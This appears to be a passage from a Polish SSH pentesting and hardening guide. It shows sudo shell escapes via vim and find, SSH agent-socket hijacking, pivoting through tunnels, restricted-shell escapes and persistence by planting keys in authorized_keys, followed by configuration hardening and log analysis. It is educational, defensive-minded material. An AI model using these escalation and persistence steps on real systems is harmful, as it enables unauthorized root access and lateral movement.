D0iMjgwIiB5PSI0MzEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjQuIMW5bGUgc2tvbmZpZ3Vyb3dhbnkgc3VkbzwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjQ1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TmllZ3JvxbpueSBwcm9ncmFtIGR6aWHFgmEgamFrbyByb290PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0NzYiIHgyPSIyODAiIHkyPSI1MTQiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSI1MTYiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTU0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBSb290PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNTgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5UZW4gcHJvZ3JhbSBvdHdpZXJhIHBvd8WCb2vEmTwvdGV4dD4KPC9zdmc+Cg==)

Gdy już jesteś w środku, zapytaj sudo, co możesz uruchomić:

```bash
sudo -l

# Jeśli vim jest dozwolony bez hasła
sudo vim -c ':!/bin/bash'

# Jeśli find jest dozwolony bez hasła
sudo find /etc/passwd -exec /bin/bash \;
```

Zarówno `vim`, jak i `find` mogą uruchamiać inne programy. Jeśli sudo wykonuje je jako root, powłoka, którą otwierają, też jest rootowa: `id` powinno odpowiedzieć `uid=0(root)`.

### Słabe klucze i certyfikaty

Błąd w OpenSSL na Debianie (CVE-2008-0166) tworzył przewidywalne klucze: jest ich niewiele i zebrano je w publicznych archiwach. Jeśli w starym `authorized_keys` znajdziesz jeden z nich, odpowiadający mu klucz prywatny jest już gotowy do pobrania. Dotyczy to bardzo starych systemów i urządzeń, których nigdy nie aktualizowano.

Niektóre firmy używają natomiast **certyfikatów SSH**: klucza podpisanego przez wewnętrzny urząd certyfikacji, ważnego dla określonych użytkowników. Jeśli taki znajdziesz, sprawdź, dla kogo jest ważny:

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

Pozycja `Principals` wymienia użytkowników, na których możesz się zalogować, a `Valid` termin ważności. Kto ukradnie klucz urzędu, może sobie podpisać certyfikat dla każdego.

## Podatności SSH, które warto sprawdzić

Dziury, które wpuszczają bez danych logowania, są rzadkie. Rozpoznasz je po wersji i programie, bo „SSH” to nie tylko OpenSSH:

| Luka | Czego dotyczy | Co umożliwia |
| --- | --- | --- |
| CVE-2024-6387 (regreSSHion) | OpenSSH od 8.5p1 do 9.7p1, nie na OpenBSD | Wykonanie kodu jako root bez logowania; zależy od precyzyjnego zgrania w czasie i wymaga bardzo wielu prób |
| CVE-2024-3094 (xz) | xz 5.6.0 i 5.6.1, opublikowane archiwa | Ukryte tylne drzwi wstawione do biblioteki `liblzma` |
| CVE-2025-32433 | Serwer SSH Erlang/OTP przed `27.3.3`, `26.2.5.11` i `25.3.2.20` | Polecenia bez danych logowania |
| CVE-2018-10933 | `libssh` przed 0.7.6 i 0.8.4 | Dostęp bez uwierzytelnienia |
| CVE-2023-48795 (Terrapin) | OpenSSH przed 9.6 i inne | Ktoś pośrodku połączenia usuwa wiadomości na początku; praktyczny wpływ niewielki |
| CVE-2023-38408 | `ssh-agent` przed 9.3p2 | Kod na komputerze tego, kto przekazuje agenta do wrogiego serwera |

`libssh` i Erlang nie są OpenSSH: rozpoznasz je po banerze. W prawdziwym teście regreSSHion zgłasza się na podstawie wersji pakietu; próba na serwerze produkcyjnym zajmuje połączenia i może odciąć administratorów.

## Tunel SSH i port forwarding: jak dotrzeć do usług wewnętrznych

Sesja SSH może przenosić inny ruch: to **port forwarding**, czyli przekierowanie portu. Administratorowi to wygodne; atakującemu to pivoting (użycie przejętej maszyny, żeby dotrzeć do innych).

| Opcja | Gdzie otwiera się port | Kiedy się przydaje |
| --- | --- | --- |
| `-L` | Na twoim komputerze | Konkretna usługa, którą widzi tylko serwer |
| `-R` | Na serwerze | Udostępnienie twojego komputera temu, kto łączy się z serwerem |
| `-D` | Na twoim komputerze, jako proxy SOCKS | Cała sieć wewnętrzna |
| `-J` | Nigdzie | Przejście przez serwer pośredni, żeby dotrzeć do kolejnego |

```bash
# Lokalnie: panel www na porcie 8080 serwera otwiera się na twoim PC
ssh -N -L 8080:localhost:8080 user@server

# Zdalnie: port 9000 serwera trafia na port 22 twojego PC
ssh -N -R 9000:localhost:22 user@server

# Dynamicznie: proxy SOCKS na porcie 1080
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# Skok: przez pierwszy serwer aż do drugiego
ssh -J user@bastion user@internal
```

`-N` nie otwiera terminala, `-f` przenosi wszystko w tło. Przy `-L` `localhost` jest widziane z perspektywy serwera, nie twojej: to najczęstszy błąd. Przez proxy SOCKS przechodzą tylko pełne połączenia TCP, więc z Nmapem potrzebne są `-sT` i `-Pn`, a skanowanie jest powolne. Port otwarty przez `-R` odpowiada tylko z poziomu samego serwera, chyba że administrator włączył `GatewayPorts`.

Istnieje też prawdziwy VPN z `-w`, ale wymaga włączenia na serwerze opcji `PermitTunnel`, która domyślnie jest wyłączona.

### SSHFS: otwórz zdalny folder tak, jakby był twój

**SSHFS** łączy folder na serwerze z folderem na twoim komputerze, przez SSH. Na serwerze nic nie instalujesz: wystarczy, że przyjmuje SFTP.

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# Kiedy skończysz
fusermount3 -u ~/mnt
```

W autoryzowanym teście wygodnie szukać haseł i kluczy narzędziami z własnego komputera. Jeśli bronisz systemu, pamiętaj, że użytkownik ograniczony do SFTP i tak może czytać wszystko, na co pozwalają mu uprawnienia.

### Użytkownik „tylko SFTP” też może otworzyć tunel

Wiele serwerów daje klientom konto, które może tylko przesyłać pliki, z `ForceCommand internal-sftp`. W naszym laboratorium zwykłe polecenie zostaje odrzucone:

```text
This service allows sftp connections only.
```

A jednak na tym samym koncie polecenie `ssh -N -L 9000:localhost:8080 user@server` otworzyło wewnętrzny panel. `ForceCommand` blokuje polecenia, a nie tunele. Kiedy w teście trafisz na dane logowania „bezużyteczne”, bo to tylko SFTP, sprawdź to, zanim je odrzucisz.

### Jak wyjść z ograniczonej powłoki

Czasem wchodzisz i możesz użyć tylko kilku poleceń, bo użytkownik ma ograniczoną powłokę. Poproś o inną już podczas logowania:

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

Druga wersja omija pliki startowe, w których zwykle siedzi blokada. Nie zadziała, jeśli ograniczenie narzuca serwer przez `ForceCommand`.

## Przejęcie sesji: agent, dodane klucze i Kerberos

Agent SSH trzyma w pamięci klucze, które już zostały odblokowane. Przy `ssh -A` administrator przenosi go na serwer, żeby przeskoczyć na kolejny. Kto jest rootem na tym serwerze, może z niego korzystać, dopóki sesja jest otwarta, nigdy nie widząc samego klucza:

```bash
# Jako root na przejętym serwerze
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l` wypisuje załadowane klucze. Ostatnia linia loguje się na kolejną maszynę z tożsamością administratora. Nowe wersje mogą umieszczać plik agenta w `~/.ssh/agent`. Jeśli administrator używa `-J` zamiast `-A`, na serwerze pośrednim nie ma już nic do ukradzenia.

Żeby wrócić później, wystarczy jedna linia więcej w `~/.ssh/authorized_keys`: twój klucz publiczny. Zmiana hasła użytkownika jej nie usuwa. W teście robi się to tylko wtedy, gdy przewidują to ustalenia, zapisuje się to i na końcu usuwa.

W sieciach Windows z maszynami Linux włączonymi do domeny SSH może przyjmować Kerberos (system biletów Active Directory). Z ważnym biletem hasło nie jest już potrzebne:

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

Potrzebna jest pełna nazwa maszyny, a nie adres IP, oraz zegar zsynchronizowany z kontrolerem domeny.

## Jak zabezpieczyć SSH: konfiguracja, kontrole i logi

Najważniejszy środek to wyłączenie logowania hasłem: za jednym zamachem eliminuje brute force, spraying i fabryczne dane logowania. Najpierw sprawdź, czy wchodzisz kluczem, i zostaw obecną sesję otwartą, dopóki testujesz. Potem wpisz w pliku w `/etc/ssh/sshd_config.d/`:

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

Zamień `admin deploy` na swoich użytkowników: kto nie jest na liście, zostaje na zewnątrz. Jeśli używasz drugiego składnika w postaci kodu, zostaw włączone `KbdInteractiveAuthentication` i wymagaj obu metod przez `AuthenticationMethods publickey,keyboard-interactive`.

> **Pułapka Ubuntu.** Dla większości opcji OpenSSH bierze **pierwszą** wartość, jaką przeczyta, a pliki w `sshd_config.d` są czytane przed `sshd_config`. Jeśli tam znajduje się `PasswordAuthentication yes` (na wielu serwerach chmurowych wstawia je `50-cloud-init.conf`), twoje `no` w głównym pliku nie ma znaczenia. U nas w laboratorium tak właśnie było.

Dlatego nie ufaj samemu plikowi: zapytaj serwer, czego faktycznie używa.

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

Jeśli druga linia zwraca `passwordauthentication yes`, szukaj pliku, który jest czytany wcześniej.

### Jak zamknąć tunele i ograniczyć zbyt szerokie uprawnienia kluczy

- **Użytkownicy SFTP**: dopisz `DisableForwarding yes` obok `ForceCommand internal-sftp`, żeby zniknęły też tunele.
- **Klucze skryptów**: przed kluczem, w `authorized_keys`, wpisz `restrict` i dozwolone polecenie, na przykład `command="/usr/local/bin/backup.sh",restrict`. Kto go ukradnie, może uruchomić tylko to polecenie: w laboratorium nawet tunel został odrzucony.
- **Agent**: używaj `-J` zamiast `-A` i ustawiaj `AllowAgentForwarding no` tam, gdzie nie jest potrzebny.
- **Tunele dla pozostałych użytkowników**: `AllowTcpForwarding no` pomaga niewiele, jeśli użytkownik ma powłokę, bo może wgrać własny program.

### Na co patrzeć w logach

Na Ubuntu komunikaty trafiają do dziennika systemowego:

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **Dużo `Failed password`, a potem `Accepted`** z tego samego adresu: może to być udany brute force albo użytkownik, który się pomylił przy wpisywaniu. Sprawdź adres, godzinę i liczbę, a dopóki tego nie wykluczysz, traktuj konto jako przejęte.
- **`Accepted publickey` z odciskiem, którego nie znasz**: sprawdź go poleceniem `ssh-keygen -l -f` na autoryzowanych kluczach. Jeden nadmiarowy to furtka zostawiona otwarta.
- **Jeden adres przeciw wielu użytkownikom**: to spraying, a blokady pojedynczych kont go nie zatrzymują.

Fail2ban czyta te komunikaty i blokuje tych, którzy nie odpuszczają. Jest przydatny na serwerach, które muszą przyjmować hasła albo mają OpenSSH bez PerSourcePenalties. Przeniesienie SSH na inny port zmniejsza hałas botów, ale pełne skanowanie i tak go znajdzie: to sposób na porządek w logach, a nie obrona. Lepiej, żeby port 22 był dostępny tylko przez VPN albo z zaufanych adresów.

## Często zadawane pytania o SSH

### Jaki jest domyślny port SSH?

Port 22 TCP. Port 2222 to najczęściej wybierany przy przenoszeniu: używa się go przez `ssh -p 2222 user@server`. Jeśli inny port odpowiada `SSH-2.0`, to też jest SSH.

### Jaki program do SSH na Windows wybrać?

Ten, który już masz: otwórz PowerShell i wpisz `ssh`. PuTTY i Bitvise przydają się, jeśli wolisz okna albo chcesz uruchamiać zapisane połączenia jednym kliknięciem. PuTTY używa własnego formatu kluczy, z rozszerzeniem `.ppk`.

### Jak skopiować plik przez SSH?

Poleceniem `scp`: najpierw plik, potem cel, jak w `scp report.txt user@TARGET_IP:/tmp/`. Dla folderu dodaj `-r`. SFTP robi to samo interaktywnie i korzysta z tego samego portu oraz tych samych danych logowania.

### Czy SSH można używać z telefonu?

Tak, przez aplikację pełniącą rolę klienta. Na Androidzie jest Termux: instalujesz pakiet `openssh` i wpisujesz `ssh user@server`, tak jak na komputerze. Na iPhonie i iPadzie potrzebna jest aplikacja z klientem SSH. Odwrotnej sytuacji, czyli logowania do iPhone'a przez SSH, Apple nie przewiduje: udaje się tylko na telefonach z jailbreakiem (czyli zdjętymi zabezpieczeniami iOS).

### Dlaczego dostaję „Permission denied (publickey)”?

Serwer przyjmuje tylko klucze i żaden z twoich nie pasuje. Sprawdź nazwę użytkownika, klucz wskazany przez `-i` i uprawnienia `authorized_keys`. Przez `ssh -v user@server` zobaczysz, jakich kluczy klient próbuje.

### Dlaczego dostaję „Connection refused”?

Serwer jest osiągalny, ale na tym porcie nikt nie odpowiada: SSH jest wyłączony, nasłuchuje na innym porcie albo zapora odrzuca połączenie. Na serwerze sprawdź przez `sudo systemctl status ssh.service`, potem spróbuj ponownie z właściwym portem i `-p`. Jeśli natomiast polecenie zawiesza się i w końcu kończy się timeoutem, zwykle zapora po cichu porzuca pakiety albo adres jest zły.

### Czy SSH jest bezpieczny, gdy port 22 jest dostępny z Internetu?

Ryzyko spada znacznie, gdy serwer przyjmuje tylko klucze, jest zaktualizowany i logowanie na roota jest wyłączone, ale wystawiona usługa dalej jest celem. Jeśli możesz, niech będzie dostępna tylko przez VPN. Przy włączonych hasłach będzie dostawać automatyczne próby bez przerwy, a wystarczy jedno słabe konto, żeby stracić serwer.

## Źródła

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
